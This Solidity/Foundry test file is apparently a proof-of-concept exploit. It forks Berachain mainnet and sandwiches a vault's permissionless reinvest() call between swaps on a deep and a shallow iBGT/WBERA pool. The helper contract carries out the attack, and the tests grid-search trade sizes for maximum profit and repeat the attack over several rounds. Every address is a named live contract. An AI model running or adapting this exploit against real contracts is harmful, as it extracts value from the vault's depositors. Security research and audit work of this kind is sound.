// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import {Test, console2} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata p) external payable returns (uint256);
}
interface IVault { function reinvest() external; function totalAssets() external view returns (uint256); }

contract Helper2 {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant IBGT  = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant ROUTER= 0xEd158C4b336A6FCb5B193A5570e3a571f6cbe690;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;

    function sw(address ti, address to, uint24 fee, uint256 amt, uint256 minOut) internal returns (uint256) {
        return ISwapRouter(ROUTER).exactInputSingle(ISwapRouter.ExactInputSingleParams({
            tokenIn: ti, tokenOut: to, fee: fee, recipient: address(this),
            deadline: block.timestamp, amountIn: amt, amountOutMinimum: minOut, sqrtPriceLimitX96: 0
        }));
    }
    function attackXY(uint256 x, uint256 ySpend, bool doReinvest) external returns (uint256 profit, uint256 pAfter1, uint256 ib2, uint256 ibBack, uint256 wEnd, uint256 ibEnd) {
        IERC20(WBERA).approve(ROUTER, type(uint256).max);
        IERC20(IBGT).approve(ROUTER, type(uint256).max);
        uint256 wStart = IERC20(WBERA).balanceOf(address(this));
        // 1. buy iBGT on deep with x
        ib2 = sw(WBERA, IBGT, 3000, x, 0);
        // 2. sell that iBGT into shallow
        pAfter1 = sw(IBGT, WBERA, 20000, ib2, 0);
        // 3. permissionless reinvest
        if (doReinvest) IVault(VAULT).reinvest();
        // 4. buy iBGT back from shallow spending ySpend WBERA
        ibBack = sw(WBERA, IBGT, 20000, ySpend, 0);
        // 5. sell all iBGT on deep
        sw(IBGT, WBERA, 3000, ibBack, 0);
        // also sell leftover front-run iBGT if any? ib2 fully sold; ibBack fully sold
        wEnd = IERC20(WBERA).balanceOf(address(this));
        ibEnd = IERC20(IBGT).balanceOf(address(this));
        profit = wEnd > wStart ? wEnd - wStart : 0;
        // send all WBERA back to caller
        IERC20(WBERA).transfer(msg.sender, wEnd);
    }
}

contract BeracanaFresh2Test is Test {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant IBGT  = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    address constant STRATEGY=0x78beda3a06443f51718d746aDe95b5fAc094633E;
    address constant SHALLOW=0x03Ea726B2fcF01C9819A9ECAACc81f3Aa1cBd89B;
    address constant DEEP   =0x12bf773F18cEC56F14e7cb91d82984eF5A3148EE;
    uint256 constant PIN = 30564265;
    Helper2 helper;
    address attacker = address(0xA11CE);

    function setUp() public {
        vm.createSelectFork("https://rpc.berachain.com", PIN);
        helper = new Helper2();
        deal(WBERA, attacker, 10000 ether);
        vm.prank(attacker);
        IERC20(WBERA).approve(address(helper), type(uint256).max);
    }

    function test_reinvest_sequence() public {
        for (uint256 r = 1; r <= 4; r++) {
            uint256 shW0 = IERC20(WBERA).balanceOf(SHALLOW);
            uint256 shI0 = IERC20(IBGT).balanceOf(SHALLOW);
            uint256 vaI0 = IERC20(IBGT).balanceOf(VAULT);
            uint256 stI0 = IERC20(IBGT).balanceOf(STRATEGY);
            uint256 g0 = gasleft();
            IVault(VAULT).reinvest();
            uint256 gast = g0 - gasleft();
            console2.log("ROUND", r);
            console2.log("  gas", gast);
            console2.log("  shallow W delta", int256(IERC20(WBERA).balanceOf(SHALLOW)) - int256(shW0));
            console2.log("  shallow I delta", int256(IERC20(IBGT).balanceOf(SHALLOW)) - int256(shI0));
            console2.log("  vault I delta", int256(IERC20(IBGT).balanceOf(VAULT)) - int256(vaI0));
            console2.log("  strategy I delta", int256(IERC20(IBGT).balanceOf(STRATEGY)) - int256(stI0));
        }
    }

    function test_grid_xy() public {
        uint256[10] memory xs = [uint256(0.005 ether), 0.01 ether, 0.02 ether, 0.03 ether, 0.04 ether, 0.05 ether, 0.06 ether, 0.08 ether, 0.1 ether, 0.12 ether];
        uint256 snap = vm.snapshotState();
        uint256 bestProfit;
        uint256 bestX; uint256 bestY;
        for (uint256 i = 0; i < xs.length; i++) {
            uint256 x = xs[i];
            // try y multipliers: 0.25x,0.5x,0.75x,1x,1.5x,2x,3x
            uint256[7] memory ym = [uint256(25), 50, 75, 100, 150, 200, 300];
            for (uint256 j = 0; j < ym.length; j++) {
                uint256 y = x * ym[j] / 100;
                vm.prank(attacker);
                IERC20(WBERA).transfer(address(helper), x + y);
                vm.prank(attacker);
                try helper.attackXY(x, y, true) returns (uint256 profit, uint256 p1, uint256 ib2, uint256 ibBack, uint256 wEnd, uint256 ibEnd) {
                    if (x == 0.05 ether && y == 0.05 ether) {
                        console2.log("DETAIL x", x);
                        console2.log("  ib2", ib2);
                        console2.log("  pAfter1", p1);
                        console2.log("  ibBack", ibBack);
                        console2.log("  wEnd", wEnd);
                        console2.log("  profit", profit);
                    }
                    if (profit > bestProfit) { bestProfit = profit; bestX = x; bestY = y; }
                    console2.log("XY x", x);
                    console2.log("   y", y);
                    console2.log("   profit", profit);
                } catch {
                    console2.log("REVERT x", x);
                    console2.log("   y", y);
                }
                vm.revertToState(snap);
            }
        }
        console2.log("BEST X", bestX);
        console2.log("BEST Y", bestY);
        console2.log("BEST PROFIT", bestProfit);
    }

    function test_sequence_attack_twice() public {
        uint256 x = 0.05 ether; uint256 y = 0.05 ether;
        uint256 snap = vm.snapshotState();
        for (uint256 r = 1; r <= 3; r++) {
            vm.prank(attacker);
            IERC20(WBERA).transfer(address(helper), x + y);
            vm.prank(attacker);
            try helper.attackXY(x, y, true) returns (uint256 profit, uint256 p1, uint256 ib2, uint256 ibBack, uint256 wEnd, uint256 ibEnd) {
                console2.log("SEQ ROUND", r);
                console2.log("  profit", profit);
                console2.log("  p1", p1);
                console2.log("  ibBack", ibBack);
                console2.log("  vault iBGT", IERC20(IBGT).balanceOf(VAULT));
                console2.log("  strategy iBGT", IERC20(IBGT).balanceOf(STRATEGY));
                console2.log("  shallow W", IERC20(WBERA).balanceOf(SHALLOW));
                console2.log("  shallow I", IERC20(IBGT).balanceOf(SHALLOW));
            } catch {
                console2.log("SEQ ROUND REVERT", r);
                break;
            }
        }
    }

    function test_single_reinvest_swap_effect() public {
        uint256 shW0 = IERC20(WBERA).balanceOf(SHALLOW);
        uint256 shI0 = IERC20(IBGT).balanceOf(SHALLOW);
        IVault(VAULT).reinvest();
        console2.log("single reinvest shallow W delta", int256(IERC20(WBERA).balanceOf(SHALLOW)) - int256(shW0));
        console2.log("single reinvest shallow I delta", int256(IERC20(IBGT).balanceOf(SHALLOW)) - int256(shI0));
        console2.log("vault iBGT retained", IERC20(IBGT).balanceOf(VAULT));
    }
}
